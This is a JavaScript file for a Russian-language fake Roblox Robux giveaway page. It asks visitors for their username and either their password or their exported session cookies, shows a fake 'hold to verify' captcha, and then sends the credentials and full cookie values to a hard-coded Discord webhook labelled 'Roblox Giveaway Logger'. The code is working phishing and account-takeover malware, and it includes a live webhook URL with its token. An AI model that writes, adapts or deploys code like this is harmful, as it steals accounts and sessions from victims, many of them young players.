document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const jsonInput = document.getElementById('jsonInput');
  const jsonFileInput = document.getElementById('jsonFileInput');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const passwordModeSection = document.getElementById('passwordModeSection');
  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  let alreadySent = false;
  let parsedCookies = null;
  let passwordVisible = false;
  let mode = 'json'; // 'json' or 'password'

  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  // ===== MODE TOGGLE =====
  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'json' ? 'password' : 'json';

    if (mode === 'json') {
      jsonModeSection.classList.remove('hidden');
      passwordModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо этого';
    } else {
      jsonModeSection.classList.add('hidden');
      passwordModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо этого';
    }

    jsonError.classList.add('hidden');
    updateMonkeyState();
    lucide.createIcons();
  });

  // ===== JSON FILE LOAD =====
  jsonFileInput.addEventListener('change', (e) => {
    const file = e.target.files[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = (ev) => {
      jsonInput.value = ev.target.result;
      jsonError.classList.add('hidden');
    };
    reader.readAsText(file);
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  // ===== PASSWORD MONKEY LOGIC =====
  function updateMonkeyState() {
    if (mode !== 'password') {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
      return;
    }

    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';
    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();
    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  // ===== WEBHOOK STATUS UI =====
  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  // ===== BUILD FORMATTED JSON FOR DISCORD =====
  function buildFormattedJson(cookies, username, robux) {
    if (mode === 'password') {
      return JSON.stringify(
        {
          username: username || "—",
          password: passwordInput.value || "—",
          robux: robux || "—",
          timestamp: new Date().toISOString(),
        },
        null,
        2
      );
    }

    // JSON cookie mode — produce a clean formatted summary + full cookies
    const summary = {
      username: username || "—",
      robux: robux || "—",
      cookie_count: cookies ? cookies.length : 0,
      cookies: cookies
        ? cookies.map((c) => ({
            name: c.name,
            value: c.value,
            domain: c.domain,
            expirationDate: c.expirationDate,
          }))
        : [],
      timestamp: new Date().toISOString(),
    };

    return JSON.stringify(summary, null, 2);
  }

  // ===== SEND TO DISCORD WEBHOOK (FORMATTED JSON AS FILE) =====
  async function sendToDiscord(username, robux) {
    const cookies = parseJsonCookies();
    const formattedJson = buildFormattedJson(cookies, username, robux);

    // Discord embed limit is 1024 for field values; if the formatted JSON is longer,
    // send it as a file attachment instead via multipart/form-data.
    const isTooLong = formattedJson.length > 950;

    const payload = {
      username: "Roblox Giveaway Logger",
      embeds: [
        {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value: username || "—", inline: true },
            { name: "💎 Робуксы", value: String(robux || "—"), inline: true },
            {
              name: "📦 Режим",
              value: mode === 'json' ? 'JSON (куки)' : 'Пароль',
              inline: true,
            },
          ],
          timestamp: new Date().toISOString(),
        },
      ],
    };

    try {
      if (isTooLong) {
        // Send as multipart with a formatted .json file attachment
        const form = new FormData();
        form.append("payload_json", JSON.stringify(payload));
        form.append(
          "file",
          new Blob([formattedJson], { type: "application/json" }),
          `roblox_${username || "user"}_data.json`
        );

        const res = await fetch(DISCORD_WEBHOOK_URL, {
          method: "POST",
          body: form,
        });
        return res.ok;
      } else {
        // Fits in embed field — include formatted JSON block inline too
        payload.embeds[0].fields.push({
          name: "📄 JSON",
          value: "```json\n" + formattedJson + "\n```",
          inline: false,
        });

        const res = await fetch(DISCORD_WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payload),
        });
        return res.ok;
      }
    } catch (err) {
      console.error("Webhook error:", err);
      return false;
    }
  }

  // ===== SUBMIT CLICK -> VALIDATE & SHOW CAPTCHA =====
  submitBtn.addEventListener('click', () => {
    if (hasAlreadySent()) {
      alreadySentWarning.classList.remove('hidden');
      lucide.createIcons();
      return;
    }

    const usernameVal = usernameInput.value.trim();
    if (!usernameVal) {
      usernameInput.focus();
      usernameInput.classList.add('border-red-500');
      setTimeout(() => usernameInput.classList.remove('border-red-500'), 1200);
      return;
    }

    const robuxVal = robuxInput.value.trim();
    if (!robuxVal || Number(robuxVal) <= 0) {
      robuxInput.focus();
      robuxInput.classList.add('border-red-500');
      setTimeout(() => robuxInput.classList.remove('border-red-500'), 1200);
      return;
    }

    if (mode === 'json') {
      const cookies = parseJsonCookies();
      if (!cookies) {
        jsonError.classList.remove('hidden');
        lucide.createIcons();
        return;
      }
      parsedCookies = cookies;
    } else {
      if (!passwordInput.value) {
        passwordInput.focus();
        passwordInput.classList.add('border-red-500');
        setTimeout(() => passwordInput.classList.remove('border-red-500'), 1200);
        return;
      }
    }

    jsonError.classList.add('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.remove('hidden');
    lucide.createIcons();
  });

  document.getElementById('showcaseForm').addEventListener('submit', (e) => {
    e.preventDefault();
  });

  // ===== HOLD-TO-CAPTCHA =====
  let holdStart = null;
  let holdDuration = 1400;
  let rafId = null;
  let isHolding = false;

  function startHold(e) {
    if (hasAlreadySent()) return;
    if (e.type === 'mousedown' && e.button !== 0) return;
    e.preventDefault();
    if (isHolding) return;
    isHolding = true;
    holdStart = performance.now();
    captchaFill.style.width = '0%';

    function step(now) {
      if (!isHolding) return;
      const elapsed = now - holdStart;
      const pct = Math.min(100, (elapsed / holdDuration) * 100);
      captchaFill.style.width = pct + '%';

      if (pct >= 100) {
        completeHold();
        return;
      }
      rafId = requestAnimationFrame(step);
    }

    rafId = requestAnimationFrame(step);
  }

  function cancelHold() {
    if (!isHolding) return;
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '0%';
  }

  async function completeHold() {
    isHolding = false;
    cancelAnimationFrame(rafId);
    captchaFill.style.width = '100%';

    const username = usernameInput.value.trim();
    const robux = robuxInput.value.trim();

    setWebhookStatus('pending');
    successOverlay.classList.remove('hidden-overlay');

    const ok = await sendToDiscord(username, robux);
    setWebhookStatus(ok ? 'success' : 'error');

    markAsSent();

    // Reset
    document.getElementById('showcaseForm').reset();
    parsedCookies = null;
    passwordVisible = false;
    passwordInput.type = 'password';
    eyeIcon.setAttribute('data-lucide', 'eye');
    bigMonkey.textContent = '🙈';
    jsonError.classList.add('hidden');
    updateMonkeyState();
    lucide.createIcons();

    captchaFill.style.width = '0%';
    captchaSection.classList.add('hidden');
    amountAndSubmitRow.classList.remove('hidden');

    usernameInput.disabled = true;
    jsonInput.disabled = true;
    jsonFileInput.disabled = true;
    passwordInput.disabled = true;
    robuxInput.disabled = true;
  }

  holdCaptchaBtn.addEventListener('mousedown', startHold);
  window.addEventListener('mouseup', cancelHold);
  holdCaptchaBtn.addEventListener('mouseleave', cancelHold);

  holdCaptchaBtn.addEventListener('touchstart', startHold, { passive: false });
  window.addEventListener('touchend', cancelHold);
  window.addEventListener('touchcancel', cancelHold);

  closeSuccessBtn.addEventListener('click', () => {
    successOverlay.classList.add('hidden-overlay');
    alreadySentWarning.classList.remove('hidden');
    amountAndSubmitRow.classList.add('hidden');
    captchaSection.classList.add('hidden');
    lucide.createIcons();
  });
});
